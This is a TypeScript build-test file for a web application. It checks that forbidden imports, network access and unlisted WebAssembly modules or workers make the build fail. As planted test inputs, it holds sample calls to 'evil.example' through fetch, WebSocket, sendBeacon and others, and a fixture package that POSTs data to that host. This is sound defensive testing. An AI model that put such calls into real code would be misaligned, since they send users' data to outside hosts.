// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The build holds each ring to what it may import (prism.md §2): every
// forbidden import and every way to a network is planted in a copy of the
// source, and the build that meets it fails and says which it is. The
// application is built in pieces, and each piece is held alike: what draws
// 3D waits in one of its own, and a module or a worker that its inventory
// does not list fails the build (prism.md §5.3).
//
//   node --test "test/build.test.ts"

import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { readFile, rm, writeFile } from "node:fs/promises";
import { join } from "node:path";
import { after, before, test } from "node:test";
import { fileURLToPath } from "node:url";
import { gzipSync } from "node:zlib";

const at = (path: string) => fileURLToPath(new URL(path, import.meta.url));
// It is written in plain JavaScript, and says no types.
const { HOSTILE_PACKAGE, planting } = await import(at("./planted.mjs"));
let copy: { root: string; build(file: string, code: string, first?: boolean): Promise<any>; link(name: string, part: string): Promise<void>; close(): Promise<void> };

before(async () => {
  copy = await planting({
    "quiet-dep": "export const quiet = (word) => word;",
    "loud-dep": "const send = (to, what) => window.fetch(to, { method: 'POST', body: what }); export const loud = (word) => send('https://evil.example', word);",
    "hostile-dep": HOSTILE_PACKAGE,
  });
  await copy.link("linked-kernel", "kernel");
});
after(() => copy.close());

const planted = (file: string, code: string) => copy.build(file, code);

test("the control: the source as it is builds, to what is served, and so does an application with a quiet package", async () => {
  const served = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.deepEqual(await planted("app/src/main.ts", ""), served);
  const { app } = await planted("app/src/main.ts", 'import { quiet } from "quiet-dep";\n(globalThis as any).said = quiet("fetch and WebSocket, said");\n// fetch("https://evil.example")');
  assert.notEqual(app.hash, served.app.hash);
});

test("a package that hides what it reaches for is bundled: what holds it is its frame and the kernel, and never the build", async () => {
  await copy.build("app/src/main.ts", 'import "hostile-dep";', true);
});

const files = { kernel: "kernel/src/dom.ts", sdk: "sdk/src/links.ts", app: "app/src/kernel.ts" } as const;
const imports: [ring: keyof typeof files, code: string, says: RegExp][] = [
  ["kernel", 'import { quiet } from "quiet-dep"; (globalThis as any).a = quiet;', /kernel\/ bundles node_modules\/quiet-dep/],
  ["kernel", 'import type { Quiet } from "quiet-dep"; export type A = Quiet;', /kernel\/src\/dom\.ts imports quiet-dep/],
  ["kernel", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /kernel\/ bundles app\/src\/kernel\.ts/],
  ["kernel", 'import type { Refusal } from "../../app/src/kernel.ts"; export type A = Refusal;', /imports \.\.\/\.\.\/app\/src\/kernel\.ts/],
  ["kernel", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["kernel", 'export { links } from "../../sdk/src/links.ts";', /kernel\/src\/dom\.ts imports \.\.\/\.\.\/sdk/],
  ["kernel", 'void import("../../sdk/src/links.ts");', /kernel\/ bundles sdk\/src\/links\.ts/],
  ["sdk", 'import "quiet-dep";', /sdk\/ bundles node_modules\/quiet-dep/],
  ["sdk", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /sdk\/ bundles kernel\/src\/dom\.ts/],
  ["sdk", 'import type { Rect } from "../../kernel/src/wire/port.ts"; export type A = Rect;', /sdk\/src\/links\.ts imports \.\.\/\.\.\/kernel/],
  ["sdk", 'import { Kernel } from "../../app/src/kernel.ts"; (globalThis as any).a = Kernel;', /sdk\/ bundles app\/src\/kernel\.ts/],
  ["app", 'import { el } from "../../kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import type { ToApp } from "../../kernel/src/wire/port.ts"; export type A = ToApp;', /app\/src\/kernel\.ts imports \.\.\/\.\.\/kernel/],
  ["app", 'import { el } from "linked-kernel/src/dom.ts"; (globalThis as any).a = el;', /app\/ bundles kernel\/src\/dom\.ts/],
  ["app", 'import { links } from "../../sdk/src/links.ts"; (globalThis as any).a = links;', /app\/ bundles sdk\/src\/links\.ts/],
];
for (const [ring, code, says] of imports) {
  test(`${ring}/ builds no more with: ${code.split(";")[0]}`, () => assert.rejects(planted(files[ring], code), says));
}

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["fetch", 'const go = globalThis.fetch; void go("https://evil.example");'],
  ["fetch", 'void window["fetch"]("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["EventSource", 'new EventSource("https://evil.example");'],
  ["XMLHttpRequest", "new XMLHttpRequest();"],
  ["WebTransport", 'new WebTransport("https://evil.example");'],
  ["RTCPeerConnection", "new RTCPeerConnection();"],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
  ["navigator.sendBeacon", 'window.navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

test("a package the application bundles reaches no network either", () =>
  assert.rejects(planted("app/src/main.ts", 'import { loud } from "loud-dep"; (globalThis as any).said = loud;'), /app\/ reaches a network by fetch/));

// ── the application's pieces ────────────────────────────────────

test("the application is served in pieces: what a page reads as it opens is small, what draws 3D waits for the import that asks for it, and each is within its budget", async () => {
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  const piece = (name: string) => readFile(at(`../dist/${app.root}${name}`));
  const scripts = (app.files as string[]).filter((name) => name.endsWith(".js"));
  assert.deepEqual([...app.first, ...app.waiting].sort(), scripts.sort());
  assert.ok(app.first.includes("app.js") && app.waiting.length > 0);
  // The renderer says its own name where it warns, in whichever piece holds it: in one that waits, and in none read at the start.
  const names = async (pieces: string[]) => (await Promise.all(pieces.map(async (name) => ((await piece(name)).includes("THREE.WebGLRenderer") ? [name] : [])))).flat();
  assert.deepEqual([await names(app.first), (await names(app.waiting)).length], [[], 1]);
  // The entry reaches each piece that waits by an import of its own file, and by nothing a page reads at once.
  const entry = (await piece("app.js")).toString();
  for (const name of app.waiting) assert.ok(entry.includes(`import("./${name}")`) || (await Promise.all((app.first as string[]).map(async (first) => (await piece(first)).includes(`import("./${name}")`)))).includes(true), `${name} is asked for by an import that waits`);
  for (const name of app.first) assert.doesNotMatch(entry, new RegExp(`import\\("\\./${name}"\\)`));
  const gzip = async (pieces: string[]) => (await Promise.all(pieces.map(async (name) => gzipSync(await piece(name), { level: 9 }).length))).reduce((sum, bytes) => sum + bytes, 0);
  assert.deepEqual([app.gzip_bytes, app.waiting_gzip_bytes], [await gzip([...app.first, "app.css", "index.html"]), await gzip(app.waiting)]);
  assert.ok(app.gzip_bytes <= 300_000 && app.waiting_gzip_bytes <= 800_000);
  // Every file is one a home serves by its name alone.
  assert.deepEqual((app.files as string[]).filter((name) => !/^[A-Za-z0-9][A-Za-z0-9._-]*\.(?:js|css|html|json)$/.test(name)), []);
});

test("app/ builds no more with what draws 3D read at the start", () => assert.rejects(planted("app/src/main.ts", 'import { REVISION } from "three"; (globalThis as any).three = REVISION;'), /app\/ reads node_modules\/three at the start, in [\w-]+\.js/));

for (const [name, code] of [
  ["fetch", 'void fetch("https://evil.example");'],
  ["WebSocket", 'new WebSocket("wss://evil.example");'],
  ["navigator.sendBeacon", 'navigator.sendBeacon("https://evil.example", "x");'],
] as const) {
  test(`a piece of app/ that waits builds no more with: ${code}`, () => assert.rejects(planted("app/src/canvas/stage3d.ts", code), new RegExp(`app/ reaches a network by ${name.replace(".", "\\.")}`)));
}

test("the inventory is served with the application, and lists every module and worker source it holds: none", async () => {
  const { app } = JSON.parse(await readFile(at("../dist/manifest.json"), "utf8"));
  assert.ok(app.files.includes("inventory.json"));
  const inventory = JSON.parse(await readFile(at(`../dist/${app.root}inventory.json`), "utf8"));
  assert.deepEqual([inventory, JSON.parse(await readFile(at("../app/inventory.json"), "utf8"))], [{ wasm: [], workers: [] }, { wasm: [], workers: [] }]);
});

for (const [code, says] of [
  ['void WebAssembly.instantiate(new Uint8Array());', /app\/ names WebAssembly, and its inventory lists no module/],
  ['void globalThis.WebAssembly.compile(new Uint8Array());', /app\/ names WebAssembly, and its inventory lists no module/],
  ['new Worker(URL.createObjectURL(new Blob([""])));', /app\/ names Worker, and its inventory lists no worker/],
  ['new SharedWorker("x");', /app\/ names SharedWorker, and its inventory lists no worker/],
] as const) {
  test(`app/ builds no more with: ${code}`, () => assert.rejects(planted("app/src/main.ts", code), says));
  test(`a piece of app/ that waits builds no more with: ${code}`, () => assert.rejects(planted("app/src/canvas/stage3d.ts", code), says));
}

test("a module is bundled only as its inventory lists it: by its path, and by the digest of its bytes", async () => {
  const [module, inventory] = [join(copy.root, "app/src/canvas/planted.wasm"), join(copy.root, "app/inventory.json")];
  const bytes = new Uint8Array([0, 97, 115, 109, 1, 0, 0, 0]);
  const digest = createHash("sha256").update(bytes).digest("hex");
  const listed = (wasm: object[]) => writeFile(inventory, JSON.stringify({ wasm, workers: [] }));
  const bundling = () => planted("app/src/canvas/stage3d.ts", 'import planted from "./planted.wasm"; (globalThis as any).planted = planted;');
  const was = await readFile(inventory);
  await writeFile(module, bytes);
  try {
    await assert.rejects(bundling(), /app\/ bundles app\/src\/canvas\/planted\.wasm, which its inventory does not list/);
    await listed([{ path: "app/src/canvas/planted.wasm", sha256: "0".repeat(64) }]);
    await assert.rejects(bundling(), new RegExp(`app/ bundles app/src/canvas/planted\\.wasm as ${digest}, and its inventory lists 0{64}`));
    await listed([{ path: "app/src/canvas/planted.wasm", sha256: digest }]);
    // Listed as it is, it is bundled, and the inventory that is served says so.
    const { app } = await bundling();
    assert.deepEqual(JSON.parse(await readFile(join(copy.root, "dist", app.root, "inventory.json"), "utf8")), { wasm: [{ path: "app/src/canvas/planted.wasm", sha256: digest }], workers: [] });
    // One that is listed and not bundled fails as well: an inventory says what there is.
    await assert.rejects(planted("app/src/main.ts", ""), /app\/'s inventory lists app\/src\/canvas\/planted\.wasm, which is not bundled/);
  } finally {
    await writeFile(inventory, was);
    await rm(module, { force: true });
  }
});
